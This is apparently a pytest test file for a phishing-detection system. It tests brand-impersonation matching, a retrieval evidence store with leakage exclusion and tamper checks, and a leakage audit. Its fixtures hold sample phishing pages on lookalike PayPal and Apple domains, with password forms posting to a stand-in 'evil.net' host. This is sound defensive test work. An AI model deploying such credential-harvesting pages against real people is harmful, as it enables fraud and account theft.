from __future__ import annotations

from pathlib import Path

import numpy as np
import pytest

from phishme.dom_card import extract_dom_card
from phishme.rag import (
    BrandProfile,
    BrandRegistry,
    EvidenceStore,
    audit_zero_leakage,
)

pytest.importorskip("faiss")


class _DeterministicTestEmbedder:
    """Tiny deterministic bag-of-keywords embedder for fast CPU tests."""

    model_id = "test-keyword-embedder-v1"
    dimension = 8

    _BUCKETS = (
        ("paypal", "payment", "invoice", "billing"),
        ("microsoft", "office", "outlook", "onedrive"),
        ("apple", "icloud", "appleid"),
        ("google", "gmail", "workspace", "drive"),
        ("bank", "chase", "wellsfargo", "citibank"),
        ("password", "verify", "suspended", "urgent", "signin"),
        ("docs", "reference", "library", "tutorial", "python"),
        ("shipping", "dhl", "fedex", "usps", "delivery"),
    )

    def embed(self, texts: list[str]) -> np.ndarray:
        matrix = np.zeros((len(texts), self.dimension), dtype=np.float32)
        for row_idx, text in enumerate(texts):
            lowered = text.lower()
            for col_idx, keywords in enumerate(self._BUCKETS):
                matrix[row_idx, col_idx] = float(sum(lowered.count(k) for k in keywords))
            norm = float(np.linalg.norm(matrix[row_idx]))
            if norm > 0:
                matrix[row_idx] /= norm
            else:
                matrix[row_idx, 0] = 1.0
        return matrix


def _sample_train_records():
    return [
        {
            "sample_id": "aaaa111122223333",
            "split": "train",
            "leakage_group": "kit-paypal-1",
            "label": 1,
            "dom_card": extract_dom_card(
                "https://paypal-verify-alert.com/signin",
                "<html><head><title>PayPal Account Suspended</title></head>"
                "<body><h1>Verify PayPal Payment</h1><form action='https://evil.net/p'>"
                "<input type='password'></form></body></html>",
            ),
        },
        {
            "sample_id": "bbbb111122223333",
            "split": "train",
            "leakage_group": "kit-paypal-2",
            "label": 1,
            "dom_card": extract_dom_card(
                "https://confirm-paypal-billing.net/login",
                "<html><head><title>PayPal Billing Update</title></head>"
                "<body><h1>Restore PayPal Billing</h1><input type='password'></body></html>",
            ),
        },
        {
            "sample_id": "cccc111122223333",
            "split": "train",
            "leakage_group": "microsoft.com",
            "label": 0,
            "dom_card": extract_dom_card(
                "https://login.microsoft.com/oauth2",
                "<html><head><title>Sign in to your Microsoft account</title></head>"
                "<body><h1>Microsoft 365</h1><p>Outlook and OneDrive workspace.</p></body></html>",
            ),
        },
        {
            "sample_id": "dddd111122223333",
            "split": "train",
            "leakage_group": "python.org",
            "label": 0,
            "dom_card": extract_dom_card(
                "https://docs.python.org/3/library/",
                "<html><head><title>Python Standard Library Reference</title></head>"
                "<body><h1>Python Tutorial</h1><p>Reference documentation for developers.</p></body></html>",
            ),
        },
    ]


def test_default_brand_registry_loads_validates_and_distinguishes_owner_from_impersonation():
    registry = BrandRegistry.load_default()
    report = registry.validate()
    assert report["valid"] is True
    assert report["brand_count"] >= 150

    legit_card = extract_dom_card(
        "https://www.paypal.com/signin",
        "<html><head><title>Log in to your PayPal account</title></head><body><h1>PayPal</h1></body></html>",
    )
    legit_matches = registry.match(legit_card, top_k=3)
    assert legit_matches
    assert legit_matches[0].brand_id == "brand:paypal"
    assert legit_matches[0].relation == "official_owner"

    phish_card = extract_dom_card(
        "https://secure-paypa1-account.com/signin",
        "<html><head><title>PayPal Security Alert</title></head><body><h1>Confirm your PayPal account</h1></body></html>",
    )
    phish_matches = registry.match(phish_card, top_k=3)
    assert phish_matches
    assert phish_matches[0].brand_id == "brand:paypal"
    assert phish_matches[0].relation == "impersonation_candidate"
    assert phish_matches[0].domain_mismatch is True


def test_brand_registry_can_add_profile_and_rejects_duplicate_official_domains():
    registry = BrandRegistry.load_default()
    added = registry.with_profile(
        BrandProfile.from_dict(
            {
                "brand_id": "brand:acme_bank",
                "name": "Acme Bank",
                "category": "banking",
                "official_domains": ["acmebank.org"],
                "aliases": ["acme bank"],
                "login_patterns": ["/login"],
                "identity_cues": ["acme banking"],
            }
        )
    )
    assert added.lookup_official_domain("acmebank.org") is not None

    with pytest.raises(ValueError, match="claimed by both"):
        registry.with_profile(
            BrandProfile.from_dict(
                {
                    "brand_id": "brand:fake_paypal",
                    "name": "Fake PayPal",
                    "category": "payments",
                    "official_domains": ["paypal.com"],
                }
            )
        )


def test_evidence_store_build_open_logo_exclusion_and_tamper_detection(tmp_path: Path):
    embedder = _DeterministicTestEmbedder()
    records = _sample_train_records()

    # Refuses indexing test split rows by default
    bad_records = [*records, {**records[0], "sample_id": "eeee9999", "split": "test"}]
    with pytest.raises(ValueError, match="refusing to index split 'test'"):
        EvidenceStore.build(bad_records, embedder=embedder, output_dir=tmp_path / "bad")

    store_dir = tmp_path / "store"
    with EvidenceStore.build(records, embedder=embedder, output_dir=store_dir) as store:
        assert store.manifest["row_count"] == 4
        assert store.manifest["split_counts"] == {"train": 4}

    with EvidenceStore.open(store_dir, embedder=embedder) as reopened:
        # Query with LOGO exclusion: kit-paypal-1 must NEVER retrieve itself!
        query_card = records[0]["dom_card"]
        bundle = reopened.retrieve(
            query_card,
            exclude_leakage_group="kit-paypal-1",
            allowed_splits=("train",),
            top_k_brands=2,
            top_k_precedents=3,
        )
        assert bundle.brand_matches
        assert bundle.brand_matches[0].brand_id == "brand:paypal"
        assert bundle.brand_matches[0].relation == "impersonation_candidate"

        returned_groups = {m.leakage_group for m in bundle.precedent_matches}
        assert "kit-paypal-1" not in returned_groups
        assert bundle.precedent_matches[0].leakage_group == "kit-paypal-2"

        prompt = bundle.to_prompt_text()
        assert "brand:paypal" in prompt
        assert bundle.precedent_matches[0].precedent_id in prompt
        assert "brand:paypal" in bundle.valid_evidence_ids()

    # Tampering with SQLite triggers SHA-256 verification failure on open
    (store_dir / "precedents.sqlite").write_bytes(b"corrupted")
    with pytest.raises(ValueError, match="SHA-256 mismatch"):
        EvidenceStore.open(store_dir, embedder=embedder)


def test_audit_zero_leakage_passes_clean_eval_and_catches_domain_or_group_overlap(tmp_path: Path):
    embedder = _DeterministicTestEmbedder()
    store_dir = tmp_path / "store"
    with EvidenceStore.build(_sample_train_records(), embedder=embedder, output_dir=store_dir):
        pass

    clean_eval = [
        {
            "sample_id": "zzzz99998888",
            "leakage_group": "unseen-kit-99",
            "registrable_domain": "unseen-domain.org",
        }
    ]
    clean_report = audit_zero_leakage(store_dir, clean_eval)
    assert clean_report.passed is True
    assert clean_report.leakage_group_overlap == 0
    assert clean_report.domain_overlap == 0

    leaky_eval = [
        {
            "sample_id": "zzzz99998888",
            "leakage_group": "kit-paypal-1",
            "registrable_domain": "paypal-verify-alert.com",
        }
    ]
    leaky_report = audit_zero_leakage(store_dir, leaky_eval)
    assert leaky_report.passed is False
    assert leaky_report.leakage_group_overlap == 1
    assert leaky_report.domain_overlap == 1


def test_brand_matching_requires_an_identity_claim_not_a_mention():
    registry = BrandRegistry.load_default()

    def relations(url: str, title: str, body: str = "") -> dict[str, str]:
        card = extract_dom_card(url, f"<html><head><title>{title}</title></head><body>{body}</body></html>")
        return {m.brand_id: m.relation for m in registry.match(card, top_k=3)}

    # Single-word brand names in the title are claims (this used to never match: tokens were mis-split).
    assert relations("https://xyz-verify.com/", "PayPal: Confirm your identity") == {
        "brand:paypal": "impersonation_candidate"
    }
    assert relations("https://tracking-parcel.top/", "DHL Express") == {"brand:dhl": "impersonation_candidate"}
    # Mentions, links, and ordinary words are not impersonation.
    shop_body = "Pay with PayPal or Apple Pay. Follow us <a href='https://facebook.com/x'>on Facebook</a>"
    assert relations("https://shop-sunglasses.com/", "Sunglasses Shop", shop_body) == {}
    assert relations("https://news-site.com/", "Apple reports record earnings") == {}
    assert relations("https://boxing-gym.com/", "Box fitness classes") == {}
    # Host stems: no substring hits for short stems, no generic first labels of official domains.
    assert relations("https://purchase-online.com/", "Free shipping on all orders") == {}
    assert relations("https://freelancer-hub.com/", "Hire freelancers") == {}
    assert relations("https://ample-store.com/", "Ample store") == {}
    assert relations("https://accounts-login.com/", "Sign in to continue") == {}
    assert relations("https://chaseonline-secure.com/", "Sign on") == {"brand:chase": "impersonation_candidate"}
    # An ambiguous name plus credential capture and a brand identity cue is still caught.
    phish_body = "Sign in with your Apple ID <form action='https://evil.net'><input type=password></form>"
    assert relations("https://xyz-verify.com/", "Apple - Sign In", phish_body) == {
        "brand:apple": "impersonation_candidate"
    }


def test_evidence_store_retrieve_skips_dense_semantic_neighbor_brands_by_default(tmp_path: Path):
    embedder = _DeterministicTestEmbedder()
    records = _sample_train_records()
    query = extract_dom_card(
        "https://sunglasses-outlet.com/",
        "<html><head><title>Sunglasses outlet</title></head><body>Free shipping on all orders</body></html>",
    )
    with EvidenceStore.build(records, embedder=embedder, output_dir=tmp_path / "store") as store:
        assert store.retrieve(query).brand_matches == ()
        with_dense = store.retrieve(query, use_dense_brand_fallback=True)
        assert all(m.relation == "semantic_neighbor" for m in with_dense.brand_matches)
